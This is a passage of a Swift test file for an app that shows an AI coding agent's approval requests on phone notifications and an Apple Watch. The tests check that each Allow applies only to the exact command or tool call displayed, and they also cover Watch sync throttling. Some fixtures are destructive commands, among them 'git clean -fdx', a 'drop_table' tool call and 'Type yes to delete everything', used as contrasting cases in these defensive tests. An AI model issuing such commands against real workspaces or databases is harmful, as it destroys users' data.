            sync(step("b.txt"))
            let current = step("b.txt")

            store.resolveWaitingStep(stepIndex: 3, decision: .allowOnce, stepOverride: current)

            let key = AntigravitySessionStore.approvalStateKey(cascadeId: Self.notificationCascadeId, step: current)
            XCTAssertNil(store.submittingApprovals[key])
            XCTAssertTrue(store.approvalFailureByKey[key]?.contains("changed") == true, "The card has to say why")

            try? await Task.sleep(for: .seconds(AntigravitySessionStore.unreadRequestHold))
            store.resolveWaitingStep(stepIndex: 3, decision: .allowOnce, stepOverride: current)
            XCTAssertEqual(store.submittingApprovals[key], .allowOnce)
        }
    }

    /// Some hosts ask for a tool without naming it; then only the call itself does.
    func testToolsTheRequestDoesNotNameAreToldApart() {
        func call(_ tool: String) -> CascadeStep {
            var step = Self.requestStep(
                RequestedInteraction(kind: .mcp, mcpServerName: "mcp-server", mcpToolName: "invoke_tool")
            )
            step.mcpToolCall = McpToolCallPayload(serverName: "demo-db", toolName: tool)
            return step
        }
        let reference = ApprovalRequestReference(step: call("list_tables"))
        XCTAssertTrue(reference.isContradicted(by: call("drop_table")))
        XCTAssertFalse(reference.isContradicted(by: call("list_tables")))
    }

    func testEveryKindOfRequestSaysWhatItIsFor() {
        let requests = [
            Self.shownStep(index: 3),
            Self.shownStep(index: 3, command: "git clean -fdx"),
            Self.requestStep(Self.fileRequest("file:///workspace/app/a.txt")),
            Self.requestStep(Self.fileRequest("file:///workspace/app/b.txt")),
            Self.requestStep(Self.downloadRequest("https://example.com/a.zip"), summary: "Download a.zip"),
            Self.requestStep(Self.downloadRequest("https://example.com/b.zip"), summary: "Download b.zip"),
            Self.requestStep(Self.uploadRequest("a.txt"), summary: "Upload a.txt"),
            Self.requestStep(Self.uploadRequest("b.txt"), summary: "Upload b.txt"),
            Self.requestStep(RequestedInteraction(kind: .sendCommandInput, rawSummary: "Type yes to continue")),
            Self.requestStep(RequestedInteraction(kind: .sendCommandInput, rawSummary: "Type yes to delete everything"))
        ]
        for (shownIndex, shown) in requests.enumerated() {
            for (liveIndex, live) in requests.enumerated() {
                let reference = ApprovalRequestReference(step: shown)
                XCTAssertEqual(reference.matches(live), shownIndex == liveIndex, "\(shownIndex) \(liveIndex)")
                XCTAssertEqual(reference.isContradicted(by: live), shownIndex != liveIndex, "\(shownIndex) \(liveIndex)")
            }
        }
    }

    private static func requestStep(
        _ request: RequestedInteraction,
        summary: String? = nil,
        askedBy asker: String? = nil
    ) -> CascadeStep {
        var step = CascadeStep(
            cascadeId: notificationCascadeId,
            stepIndex: 3,
            type: .generic,
            status: .waiting,
            requestedInteraction: request,
            fallbackSummary: summary
        )
        step.sourceCascadeId = asker
        step.sourceStepIndex = asker.map { _ in 3 }
        return step
    }

    private static func fileRequest(_ path: String) -> RequestedInteraction {
        RequestedInteraction(kind: .filePermission, filePermission: FilePermissionInteractionSpec(absolutePathUri: path))
    }

    private static func downloadRequest(_ url: String) -> RequestedInteraction {
        RequestedInteraction(
            kind: .downloadUrl,
            downloadUrl: DownloadUrlInteractionSpec(url: url, origin: "example.com", fileName: "demo.zip")
        )
    }

    private static func uploadRequest(_ fileName: String) -> RequestedInteraction {
        RequestedInteraction(
            kind: .browserUpload,
            browserUpload: BrowserUploadInteractionSpec(origin: "https://example.com", fileNames: [fileName])
        )
    }

    func testRequestReferenceTellsRequestsApart() throws {
        let main = Self.shownStep(index: 5)
        let subagent = Self.shownStep(index: 5, sourceCascadeId: "subagent-1")
        let shown = try XCTUnwrap(ApprovalRequestReference(encoded: ApprovalRequestReference(step: subagent).encoded))

        XCTAssertTrue(shown.matches(subagent))
        XCTAssertFalse(shown.matches(main))
        XCTAssertFalse(shown.matches(Self.shownStep(index: 5, command: "make clean", sourceCascadeId: "subagent-1")))
        var settled = subagent
        settled.status = .done
        XCTAssertFalse(shown.matches(settled))
        XCTAssertNil(ApprovalRequestReference(encoded: "not a reference"))
        XCTAssertNil(ApprovalRequestReference(encoded: nil))
    }

    func testRequestReferenceCoversWhatThePreviewLeavesOut() throws {
        func tool(_ arguments: String) -> CascadeStep {
            CascadeStep(
                cascadeId: Self.notificationCascadeId,
                stepIndex: 5,
                type: .mcpToolCall,
                status: .waiting,
                mcpToolCall: McpToolCallPayload(serverName: "demo-db", toolName: "drop_table", argumentsPreview: arguments)
            )
        }
        let pairs = [
            (Self.shownStep(index: 5), Self.shownStep(index: 5, cwd: "/production")),
            (tool(#"{"table":"drafts"}"#), tool(#"{"table":"orders"}"#))
        ]
        for (shownStep, other) in pairs {
            let shown = try XCTUnwrap(ApprovalRequestReference(encoded: ApprovalRequestReference(step: shownStep).encoded))
            XCTAssertTrue(shown.matches(shownStep))
            XCTAssertFalse(shown.matches(other))
        }
        // A summary may not name the folder; that does not make it another request.
        XCTAssertTrue(ApprovalRequestReference(step: Self.shownStep(index: 5, cwd: "")).matches(Self.shownStep(index: 5)))
    }

    func testOnlyAMessageThatWaitsForAGoAheadCountsAsAReview() {
        var step = CascadeStep(cascadeId: Self.notificationCascadeId, stepIndex: 5, type: .notifyUser, status: .waiting)
        XCTAssertTrue(step.asksOnlyForReview)
        step.requestedInteraction = RequestedInteraction(kind: .executeUrl)
        XCTAssertFalse(step.asksOnlyForReview)
        XCTAssertFalse(Self.shownStep(index: 5).asksOnlyForReview)
    }

    @MainActor
    func testApprovingAPlanNeverApprovesAWaitingAction() async throws {
        let engine = WatchSyncTestKmpEngineDouble()
        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.activeCascadeId = Self.notificationCascadeId
        store.stepsByCascadeId = [Self.notificationCascadeId: [Self.shownStep(index: 3)]]
        store.composerDraftText = "half-written reply"

        store.approveArtifactPlan(artifactPath: "/brain/implementation_plan.md")

        let queued = store.activeSteps.contains { ($0.userInput ?? "").contains("proceed with the implementation plan") }
        XCTAssertTrue(queued, "The go-ahead is sent as a message instead")
        XCTAssertEqual(store.composerDraftText, "half-written reply")
        try await Task.sleep(for: .milliseconds(100))
        let decided = await engine.resolvedInteractions.map(\.stepIndex)
        XCTAssertEqual(decided, [])
    }

    @MainActor
    func testAnExpiredSignInDuringANotificationDecisionAsksForANewOne() async {
        let engine = WatchSyncTestKmpEngineDouble()
        await engine.setInteractionError(AntigravityRPCError.unauthorized("Unauthenticated"))
        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.activeHost.channel = .cloudRelay
        store.stepsByCascadeId = [Self.notificationCascadeId: [Self.shownStep(index: 3)]]

        let sent = await store.resolveShownApproval(
            Self.notificationCascadeId,
            requestId: ApprovalRequestReference(step: Self.shownStep(index: 3)).encoded,
            allow: true
        )

        XCTAssertFalse(sent)
        XCTAssertTrue(store.isCloudReauthRequired)
    }

    @MainActor
    func testShownSubagentRequestIsDecidedWhenTheMainAgentWaitsAtTheSameNumber() async {
        let engine = WatchSyncTestKmpEngineDouble()
        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        let subagent = Self.shownStep(index: 5, sourceCascadeId: "subagent-1")
        store.summaries = [
            CascadeSummary(
                cascadeId: Self.notificationCascadeId,
                title: "Two requests",
                workspaceUri: "file:///workspace/app",
                status: .waiting,
                stepCount: 6,
                currentStepIndex: 6,
                totalSteps: 6,
                pendingWaitingSteps: [Self.shownStep(index: 5), subagent]
            )
        ]

        let sent = await store.resolveShownApproval(
            Self.notificationCascadeId,
            requestId: ApprovalRequestReference(step: subagent).encoded,
            allow: true
        )

        XCTAssertTrue(sent)
        let targets = await engine.resolvedTargets
        XCTAssertEqual(targets, ["subagent-1"])
    }

    /// The text of a notification and its Allow must be about the same request.
    @MainActor
    func testNotificationTextAndItsAllowAreAboutTheSameRequest() throws {
        let store = AntigravitySessionStore.makeLiveStore()
        store.summaries = [
            CascadeSummary(
                cascadeId: Self.notificationCascadeId,
                title: "Two requests",
                workspaceUri: "file:///workspace/app",
                status: .waiting,
                stepCount: 6,
                currentStepIndex: 6,
                totalSteps: 6,
                pendingInteractionTitle: "make first",
                pendingWaitingSteps: [
                    Self.shownStep(index: 3, command: "make first"),
                    Self.shownStep(index: 5, command: "make second")
                ]
            )
        ]
        var delivered: LocalNotificationEvent?
        store.onLocalNotificationEvent = { delivered = $0 }

        store.evaluateNotificationTransition(
            cascadeId: Self.notificationCascadeId,
            title: "Two requests",
            previousStatus: .inProgress,
            newStatus: .waiting,
            stepCount: 6,
            pendingActionPreview: "make first"
        )

        let event = try XCTUnwrap(delivered)
        XCTAssertEqual(event.approvalStep?.stepIndex, 5)
        XCTAssertTrue(event.body.contains("make second"), event.body)
    }

    /// The summary title can describe a subagent's request while the Watch's Allow names the main one.
    @MainActor
    func testWatchTextAndItsAllowAreAboutTheSameRequest() throws {
        let store = AntigravitySessionStore.makeLiveStore()
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isDeviceNetworkReachable = true
        store.activeHost.isOnline = true
        store.activeCascadeId = Self.notificationCascadeId
        var shown = Self.shownStep(index: 5, command: "make main")
        shown.runCommand = nil
        store.summaries = [
            CascadeSummary(
                cascadeId: Self.notificationCascadeId,
                title: "Two requests",
                workspaceUri: "file:///workspace/app",
                status: .waiting,
                stepCount: 6,
                currentStepIndex: 6,
                totalSteps: 6,
                pendingInteractionTitle: "make subagent",
                pendingWaitingSteps: [shown]
            )
        ]

        let approval = try XCTUnwrap(WatchCompanionProjector.project(from: store).activeApproval)

        XCTAssertEqual(approval.commandLine, "make main")
        XCTAssertNotEqual(approval.detailSummary, "make subagent")
        XCTAssertEqual(approval.requestId, ApprovalRequestReference(step: shown).encoded)
    }

    private static let notificationCascadeId = "cas-notif-unloaded"

    private static func shownStep(
        index: Int,
        command: String = "git status",
        cwd: String = "/workspace/app",
        sourceCascadeId: String? = nil
    ) -> CascadeStep {
        CascadeStep(
            cascadeId: notificationCascadeId,
            stepIndex: index,
            type: .runCommand,
            status: .waiting,
            runCommand: RunCommandPayload(
                commandId: "cmd-\(index)",
                commandLine: command,
                proposedCommandLine: command,
                cwd: cwd
            ),
            requestedInteraction: RequestedInteraction(
                kind: .runCommand,
                runCommand: RunCommandInteractionSpec(proposedCommandLine: command, cwd: cwd)
            ),
            sourceStepIndex: sourceCascadeId == nil ? nil : index,
            sourceCascadeId: sourceCascadeId
        )
    }

    @MainActor
    func testApprovalIsRefusedWhenMainAgentAndSubagentWaitAtTheSameNumber() async {
        let engine = WatchSyncTestKmpEngineDouble()
        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        let cid = "cas-same-number"
        func waiting(sourceCascadeId: String?) -> CascadeStep {
            CascadeStep(
                cascadeId: cid,
                stepIndex: 5,
                type: .runCommand,
                status: .waiting,
                requestedInteraction: RequestedInteraction(
                    kind: .runCommand,
                    runCommand: RunCommandInteractionSpec(proposedCommandLine: "make demo", cwd: "/workspace/app")
                ),
                sourceStepIndex: sourceCascadeId == nil ? nil : 5,
                sourceCascadeId: sourceCascadeId
            )
        }
        store.summaries = [
            CascadeSummary(
                cascadeId: cid,
                title: "Two requests",
                workspaceUri: "file:///workspace/app",
                status: .waiting,
                stepCount: 6,
                currentStepIndex: 6,
                totalSteps: 6,
                pendingWaitingSteps: [waiting(sourceCascadeId: nil), waiting(sourceCascadeId: "subagent-1")]
            )
        ]

        let sent = await store.resolveWaitingApprovalForConversation(cid, allow: true, preferredStepIndex: 5)

        XCTAssertFalse(sent)
        let decided = await engine.resolvedInteractions.map(\.stepIndex)
        XCTAssertEqual(decided, [])
    }

    /// Taps a notification action while step 3 waits on the host and no steps are in memory.
    @MainActor
    private func runUnloadedNotificationApproval(
        shown: CascadeStep?,
        allow: Bool = true,
        hostAnswer: Error? = nil
    ) async -> (sent: Bool, decidedSteps: [Int]) {
        let engine = WatchSyncTestKmpEngineDouble()
        await engine.configure(
            summaries: [],
            stepsByCascadeId: [Self.notificationCascadeId: [Self.shownStep(index: 3)]]
        )
        await engine.setInteractionError(hostAnswer)

        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isDeviceNetworkReachable = true
        store.activeHost.isOnline = true
        store.summaries = [
            CascadeSummary(
                cascadeId: "cas-notif-unloaded",
                title: "Notification action with unloaded steps",
                workspaceUri: "file:///workspace/app",
                status: .waiting,
                stepCount: 4,
                currentStepIndex: 4,
                totalSteps: 4,
                pendingInteractionTitle: "git status",
                pendingWaitingSteps: []
            )
        ]
        store.stepsByCascadeId = [:]

        let sent = await store.resolveNotificationApprovalAction(
            cascadeId: "cas-notif-unloaded",
            requestId: shown.map { ApprovalRequestReference(step: $0).encoded },
            allow: allow
        )
        if !sent {
            XCTAssertEqual(store.activeRoute, .cascadeChat("cas-notif-unloaded"))
        }
        return (sent, await engine.resolvedInteractions.map(\.stepIndex))
    }

    @MainActor
    func testRefreshForWatchSyncAbortsWhenHostSwitchGenerationChangesMidFlight() async {
        let engine = WatchSyncTestKmpEngineDouble()
        let focusSummary = CascadeSummary(
            cascadeId: "cas-gen-focus",
            title: "Generation focus",
            workspaceUri: "file:///workspace/app",
            status: .inProgress,
            stepCount: 3,
            currentStepIndex: 3,
            totalSteps: 3
        )
        let staleStep = CascadeStep(
            cascadeId: "cas-gen-focus",
            stepIndex: 2,
            type: .plannerResponse,
            status: .done,
            plannerResponse: PlannerResponsePayload(response: "Stale host reply")
        )
        await engine.configure(
            summaries: [focusSummary],
            stepsByCascadeId: ["cas-gen-focus": [staleStep]]
        )

        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isDeviceNetworkReachable = true
        store.activeHost.isOnline = true
        store.activeCascadeId = "cas-gen-focus"
        store.suspendNetworkingForBackground()

        await engine.setOnRefreshLatestSteps {
            await MainActor.run {
                store.hostSwitchGeneration &+= 1
            }
        }

        await store.refreshForWatchSync(focusCascadeId: "cas-gen-focus")

        XCTAssertTrue(store.stepsByCascadeId["cas-gen-focus"] == nil)
        XCTAssertTrue(store.activeSteps.isEmpty)
    }

    @MainActor
    func testSuspendedRefreshWorkspacesAndSummariesDoesNotStartOfflineRecoveryLoop() async {
        let engine = WatchSyncTestKmpEngineDouble()
        await engine.configure(
            summaries: [],
            stepsByCascadeId: [:],
            succeededInstanceUuids: [],
            cloudSucceeded: false
        )

        let store = AntigravitySessionStore.makeLiveStore()
        let macHost = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/mac-1")!,
            isOnline: true,
            latencyMs: 20
        )
        store.kmpEngine = engine
        store.hosts = [macHost]
        store.activeHost = macHost
        store.selectedHostScope = .localHost(id: "mac-1", name: "MacBook Pro")
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isDeviceNetworkReachable = true
        store.suspendNetworkingForBackground()
        XCTAssertTrue(store.isNetworkingSuspended)

        for _ in 0..<4 {
            await store.refreshWorkspacesAndSummaries(
                forceFullSync: false,
                includeAutomations: false,
                skipRelayMetadataProbe: true,
                targetScope: .localHost(id: "mac-1", name: "MacBook Pro"),
                silent: true,
                allowWhileNetworkingSuspended: true
            )
        }

        XCTAssertFalse(store.isLiveBackendConnected)
        XCTAssertTrue(store.summaryPollingTask == nil, "Suspended background Watch sync must not start foreground offline recovery loop")
    }

    // MARK: - Battery & Sync Efficiency Guardrails (Watch Background Throttling, Complications & Live Activity Dedup)

    func testWatchSyncDeliveryPolicySkipsStreamingChurnAndDoubleContextWrites() {
        let base = WatchVerificationFixtures.makeSnapshot(for: .sessions)
        let now = Date(timeIntervalSince1970: 1_760_001_000)

        // 1. Streaming chat text mutation while Watch is NOT reachable must NOT wake Watch via applicationContext.
        var streamed = base
        if !streamed.sessions.isEmpty {
            streamed.sessions[0].recentMessages.append(
                WatchChatBubbleItem(id: "stream-chunk-1", isUser: false, text: "Streaming token delta...")
            )
        }
        XCTAssertTrue(base.backgroundContextEquals(streamed))
        let bgStreamingDecision = WatchSyncDeliveryPolicy.decide(
            snapshot: streamed,
            lastLiveSnapshot: nil,
            lastContextSnapshot: base,
            lastContextDispatchedAt: now.addingTimeInterval(-1),
            now: now,
            isReachable: false,
            isWatchAppInstalled: true,
            suppressLiveMessage: false,
            immediate: false,
            force: false
        )
        XCTAssertFalse(bgStreamingDecision.shouldSendLiveMessage)
        XCTAssertFalse(bgStreamingDecision.shouldUpdateApplicationContext)

        // 2. Non-urgent step progress tick while Watch is NOT reachable is throttled until backgroundContextMinInterval (30s).
        var stepped = base
        if streamed.sessions.count > 1 {
            stepped.sessions[1].currentStepIndex += 1
        }
        let throttledStepDecision = WatchSyncDeliveryPolicy.decide(
            snapshot: stepped,
            lastLiveSnapshot: nil,
            lastContextSnapshot: base,
            lastContextDispatchedAt: now.addingTimeInterval(-5),
            now: now,
            isReachable: false,
            isWatchAppInstalled: true,
            suppressLiveMessage: false,
            immediate: false,
            force: false
        )
        XCTAssertFalse(throttledStepDecision.shouldUpdateApplicationContext)

        let allowedAfterWindow = WatchSyncDeliveryPolicy.decide(
            snapshot: stepped,
            lastLiveSnapshot: nil,
            lastContextSnapshot: base,
            lastContextDispatchedAt: now.addingTimeInterval(-WatchSyncDeliveryPolicy.backgroundContextMinInterval),
            now: now,
            isReachable: false,
            isWatchAppInstalled: true,
            suppressLiveMessage: false,
            immediate: false,
            force: false
        )
        XCTAssertTrue(allowedAfterWindow.shouldUpdateApplicationContext)

        // 3. Urgent state transition (approval cleared or host offline) flushes immediately even inside the 30s window.
        var approvalCleared = base
        approvalCleared.activeApproval = nil
        if !approvalCleared.sessions.isEmpty {
            approvalCleared.sessions[0].status = .done
            approvalCleared.sessions[0].pendingApproval = nil
        }
        XCTAssertTrue(approvalCleared.hasUrgentBackgroundTransition(from: base))
        let urgentDecision = WatchSyncDeliveryPolicy.decide(
            snapshot: approvalCleared,
            lastLiveSnapshot: nil,
            lastContextSnapshot: base,
            lastContextDispatchedAt: now.addingTimeInterval(-2),
            now: now,
            isReachable: false,
            isWatchAppInstalled: true,
            suppressLiveMessage: false,
            immediate: false,
            force: false
        )
        XCTAssertTrue(urgentDecision.shouldUpdateApplicationContext)

        // 4. When Watch IS reachable, deliver ONLY via live sendMessage — never double-write updateApplicationContext.
        let liveDecision = WatchSyncDeliveryPolicy.decide(
            snapshot: streamed,
            lastLiveSnapshot: base,
            lastContextSnapshot: base,
            lastContextDispatchedAt: now.addingTimeInterval(-120),
            now: now,
            isReachable: true,
            isWatchAppInstalled: true,
            suppressLiveMessage: false,
            immediate: false,
            force: false
        )
        XCTAssertTrue(liveDecision.shouldSendLiveMessage)
        XCTAssertFalse(liveDecision.shouldUpdateApplicationContext)

        // 5. When replyHandler already delivers the snapshot (suppressLiveMessage == true), do not send duplicate context.
        let replyDecision = WatchSyncDeliveryPolicy.decide(
            snapshot: streamed,
            lastLiveSnapshot: base,
            lastContextSnapshot: base,
            lastContextDispatchedAt: now.addingTimeInterval(-120),
            now: now,
            isReachable: true,
            isWatchAppInstalled: true,
            suppressLiveMessage: true,
            immediate: true,
            force: true
        )
        XCTAssertFalse(replyDecision.shouldSendLiveMessage)
        XCTAssertFalse(replyDecision.shouldUpdateApplicationContext)
    }

    func testComplicationContentSignatureIgnoresChatChurnAndDetectsDisplayChanges() throws {
        let base = WatchVerificationFixtures.makeSnapshot(for: .sessions)

        var chatOnly = base
        chatOnly.sessions[0].recentMessages.append(
            WatchChatBubbleItem(id: "m-extra", isUser: false, text: "More details in chat")
        )
        chatOnly.sessions[0].artifactSummary = nil
        chatOnly.sessions[0].changes = nil
        XCTAssertEqual(base.complicationContentSignature, chatOnly.complicationContentSignature)

        var hostOffline = base
        hostOffline.activeDeviceOnline = false
        XCTAssertNotEqual(base.complicationContentSignature, hostOffline.complicationContentSignature)

        var approvalChanged = base
        approvalChanged.activeApproval = nil
        approvalChanged.sessions[0].status = .running
        approvalChanged.sessions[0].pendingApproval = nil
        XCTAssertNotEqual(base.complicationContentSignature, approvalChanged.complicationContentSignature)

        // Verify single-encode persistence round-trip.
        let encoded = try XCTUnwrap(WatchConnectivityCodec.encodeSnapshot(base))
        XCTAssertTrue(WatchComplicationSnapshotStore.saveEncoded(encoded))
        let loaded = try XCTUnwrap(WatchComplicationSnapshotStore.load())
        XCTAssertEqual(loaded.activeDeviceName, base.activeDeviceName)
        XCTAssertEqual(loaded.sessions.count, base.sessions.count)
    }

    @MainActor
    func testBackgroundProjectorPreloadZeroOmitsHeavyDetailsWhilePreservingApprovals() {
        let store = AntigravitySessionStore.makeESDDVerificationStore()
        let bgSnapshot = WatchCompanionProjector.project(from: store, preloadDetailCount: 0)

        XCTAssertFalse(bgSnapshot.sessions.isEmpty)
        XCTAssertNotNil(bgSnapshot.activeApproval)
        for session in bgSnapshot.sessions {
            XCTAssertTrue(session.recentMessages.isEmpty, "Background context should omit heavy chat messages")
            XCTAssertNil(session.artifactSummary, "Background context should omit artifact summaries")
            XCTAssertNil(session.changes, "Background context should omit file diff trees")
            XCTAssertFalse(session.hasHydratedDetails)
        }
    }

    func testLiveActivitySemanticBroadcastEqualsIgnoresVolatileClockFields() {
        let now = Date(timeIntervalSince1970: 1_760_002_000)
        let first = AntigravityActivityAttributes.ContentState(
            statusRaw: CortexStepStatus.inProgress.jsonName,
            currentStepIndex: 3,
            totalSteps: 7,
            activeToolAction: "Running tests",
            elapsedSeconds: 120,
            runningTaskCount: 1,
            waitingTaskCount: 0,
            startedAt: now.addingTimeInterval(-120),
            focusTitle: "Rate limiter",
            focusCascadeId: "cas-1",
            topAgents: [
                AntigravityActivityAttributes.AgentSummaryItem(
                    id: "cas-1",
                    title: "Rate limiter",
                    subtitle: "MacBook Pro · 3 of 7 done",
                    phase: .running,
                    trailingLabel: "2:00",
                    startedAt: now.addingTimeInterval(-120),
                    shownAt: now
                )
            ],
            shownAt: now
        )
        var sixSecondsLater = first
        sixSecondsLater.elapsedSeconds = 126
        sixSecondsLater.shownAt = now.addingTimeInterval(6)
        sixSecondsLater.topAgents?[0].trailingLabel = "2:06"
        sixSecondsLater.topAgents?[0].shownAt = now.addingTimeInterval(6)

        XCTAssertTrue(first.semanticBroadcastEquals(sixSecondsLater))

        // A card that is paused later shows the time its clocks had reached, not that of the last update.
        let paused = first.stoppingClocks(at: now.addingTimeInterval(30))
        XCTAssertEqual(paused.topAgents?[0].trailingLabel, "2:30")
        XCTAssertEqual(paused.elapsedSeconds, 150)

        // Without a start time the row's clock is plain text, which only moves when an update is sent.
        var plainText = first
        plainText.topAgents?[0].startedAt = nil
        var plainTextLater = sixSecondsLater
        plainTextLater.topAgents?[0].startedAt = nil
        XCTAssertFalse(plainText.semanticBroadcastEquals(plainTextLater))

        var stepAdvanced = sixSecondsLater
        stepAdvanced.currentStepIndex = 4
        XCTAssertFalse(first.semanticBroadcastEquals(stepAdvanced))

        var actionChanged = sixSecondsLater
        actionChanged.activeToolAction = "Formatting diff"
        XCTAssertFalse(first.semanticBroadcastEquals(actionChanged))
    }

    @MainActor
    func testProjectorBoundsDefaultWireProjectionForLargeSummaryCatalogs() throws {
        let store = AntigravitySessionStore.makeLiveStore()
        let macBook = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/mac-1")!,
            isOnline: true,
            latencyMs: 20
        )
        store.hosts = [macBook]
        store.activeHost = macBook
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.selectedHostScope = .allHosts

        let base = Date(timeIntervalSince1970: 1_760_010_000)
        var summaries: [CascadeSummary] = []
        summaries.reserveCapacity(800)
        for idx in 0..<798 {
            summaries.append(
                CascadeSummary(
                    cascadeId: "cas-bulk-\(idx)",
                    title: "Bulk conversation \(idx)",
                    projectSlug: "pocketion",
                    workspaceUri: "file:///Users/dev/pocketion",
                    branchName: "main",
                    status: .done,
                    stepCount: 12,
                    currentStepIndex: 12,
                    totalSteps: 12,
                    updatedAt: base.addingTimeInterval(TimeInterval(-idx * 60)),
                    modelLabel: "Gemini",
                    originInstanceUuid: "mac-1",
                    originHostName: "MacBook Pro"
                )
            )
        }
        summaries.append(
            CascadeSummary(
                cascadeId: "cas-running-priority",
                title: "Active run",
                projectSlug: "pocketion",
                workspaceUri: "file:///Users/dev/pocketion",
                branchName: "main",
                status: .inProgress,
                stepCount: 5,
                currentStepIndex: 5,
                totalSteps: 8,
                updatedAt: base.addingTimeInterval(-99_999),
                modelLabel: "Gemini",
                originInstanceUuid: "mac-1",
                originHostName: "MacBook Pro"
            )
        )
        summaries.append(
            CascadeSummary(
                cascadeId: "cas-waiting-priority",
                title: "Needs approval",
                projectSlug: "pocketion",
                workspaceUri: "file:///Users/dev/pocketion",
                branchName: "main",
                status: .waiting,
                stepCount: 4,
                currentStepIndex: 4,
                totalSteps: 4,
                updatedAt: base.addingTimeInterval(-120_000),
                modelLabel: "Gemini",
                pendingInteractionTitle: "Run swift test",
                originInstanceUuid: "mac-1",
                originHostName: "MacBook Pro"
            )
        )
        store.summaries = summaries

        let projected = WatchCompanionProjector.project(from: store, preloadDetailCount: 0)
        XCTAssertEqual(projected.sessions.count, WatchCompanionProjector.defaultMaxWireSessions)
        XCTAssertEqual(projected.sessions[0].cascadeId, "cas-waiting-priority")
        XCTAssertEqual(projected.sessions[1].cascadeId, "cas-running-priority")
        XCTAssertEqual(projected.activeApproval?.cascadeId, "cas-waiting-priority")

        let packed = try XCTUnwrap(WatchConnectivityCodec.compactSnapshotForWire(projected))
        XCTAssertLessThanOrEqual(packed.data.count, WatchConnectivityCodec.maxWirePayloadBytes)
        XCTAssertEqual(packed.snapshot.sessions.first?.cascadeId, "cas-waiting-priority")

        // Explicit `maxSessions: nil` remains available for unbounded projection callers.
        let unbounded = WatchCompanionProjector.project(from: store, maxSessions: nil, preloadDetailCount: 0)
        XCTAssertEqual(unbounded.sessions.count, 800)
    }

    @MainActor
    func testSelectCascadeCoalescesUnreadClearIntoSingleSummaryRevisionAndWatchCallback() {
        let store = AntigravitySessionStore.makeLiveStore()
        let macBook = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/mac-1")!,
            isOnline: true,
            latencyMs: 20
        )
        store.hosts = [macBook]
        store.activeHost = macBook
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.summaries = [
            CascadeSummary(
                cascadeId: "cas-unread-1",
                title: "Unread chat",
                projectSlug: "pocketion",
                workspaceUri: "file:///Users/dev/pocketion",
                branchName: "main",
                status: .done,
                stepCount: 6,
                currentStepIndex: 6,
                totalSteps: 6,
                isUnread: true,
                modelLabel: "Gemini",
                originInstanceUuid: "mac-1",
                originHostName: "MacBook Pro"
            )
        ]

        let revBefore = store.sidebarSnapshotRevision
        var watchCallbacks: [Bool] = []
        store.onWatchCompanionStateDidChange = { immediate in
            watchCallbacks.append(immediate)
        }

        store.selectCascade("cas-unread-1")

        XCTAssertFalse(store.summaries[0].isUnread)
        XCTAssertEqual(store.sidebarSnapshotRevision, revBefore + 1)
        XCTAssertEqual(watchCallbacks.count, 1)
        XCTAssertEqual(watchCallbacks.first, false)
    }

    @MainActor
    func testSummariesDidSetCachedWaitingSignatureDetectsApprovalTransitions() {
        let store = AntigravitySessionStore.makeLiveStore()
        let waitingSummary = CascadeSummary(
            cascadeId: "cas-wait-1",
            title: "Approval task",
            projectSlug: "pocketion",
            workspaceUri: "file:///Users/dev/pocketion",
            branchName: "main",
            status: .waiting,
            stepCount: 3,
            currentStepIndex: 3,
            totalSteps: 3,
            modelLabel: "Gemini",
            pendingInteractionTitle: "Run tests"
        )
        // Populate initial waiting state BEFORE attaching callback to verify cold cache initialization.
        store.summaries = [waitingSummary]

        var callbacks: [Bool] = []
        store.onWatchCompanionStateDidChange = { immediate in
            callbacks.append(immediate)
        }

        // Unchanged waiting signature (only title edited) -> non-immediate callback.
        var sameWaiting = waitingSummary
        sameWaiting.title = "Approval task updated"
        store.summaries = [sameWaiting]
        XCTAssertEqual(callbacks, [false])

        // Resolving waiting -> done -> immediate callback.
        var resolved = sameWaiting
        resolved.status = .done
        resolved.pendingInteractionTitle = nil
        store.summaries = [resolved]
        XCTAssertEqual(callbacks, [false, true])

        // Re-entering waiting -> immediate callback.
        store.summaries = [waitingSummary]
        XCTAssertEqual(callbacks, [false, true, true])
    }
}

private actor WatchSyncTestKmpEngineDouble: AntigravityKmpEnginePort {
    nonisolated var engineName: String { "WatchSyncTestKmpEngineDouble" }
    nonisolated var lastHandshakeDiagnostic: String { "engine=WatchSyncTestKmpEngineDouble" }
    nonisolated var validatesRelayCommandBeforeWrite: Bool { false }

    var summariesToReturn: [CascadeSummary] = []
    var stepsByCascadeId: [String: [CascadeStep]] = [:]
    var succeededInstanceUuidsToReturn: [String] = ["mac-1"]
    var cloudSucceededToReturn: Bool = true
    var onRefreshLatestSteps: (@Sendable () async -> Void)? = nil
    var resetPoolReasons: [String] = []
    var refreshSummariesCount: Int = 0
    var refreshLatestStepsCalls: [String] = []
    var checkApprovalStepCount: Int = 0
    var resolvedInteractions: [(stepIndex: Int, decision: InteractionDecision)] = []
    var resolvedTargets: [String] = []
    private var interactionError: Error?

    func setInteractionError(_ error: Error?) {
        interactionError = error
    }

    func configure(
        summaries: [CascadeSummary],
        stepsByCascadeId: [String: [CascadeStep]],
        succeededInstanceUuids: [String] = ["mac-1"],
